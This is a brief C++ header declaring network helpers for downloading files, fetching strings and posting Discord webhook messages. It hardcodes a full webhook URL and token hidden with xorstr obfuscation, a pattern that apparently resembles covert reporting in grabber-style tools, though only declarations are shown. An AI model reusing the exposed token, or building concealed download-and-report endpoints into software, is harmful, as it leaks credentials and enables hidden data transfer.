#pragma once
#include "../Libs/xorstr.hpp"
#include <string>

#define CURL_STATICLIB
#define WEBHOOK_ADDRESS xorstr_("https://discord.com/api/webhooks/1442915151975288994/tfvmGC288oHqkGaJ0Wn4N-6fKjlARmTm2IFnr8PvU1sdL56iqD6o1Rrj3Prf1Ebs6ptS")

namespace NetworkUtil {
	bool canAccessInternet();
	bool downloadFile(std::string name, std::string path, std::string url);
	bool sendWebhook(const char* botName, const char* content, const char* webhookAddr);
	std::string getStrings(const std::string& url);
}
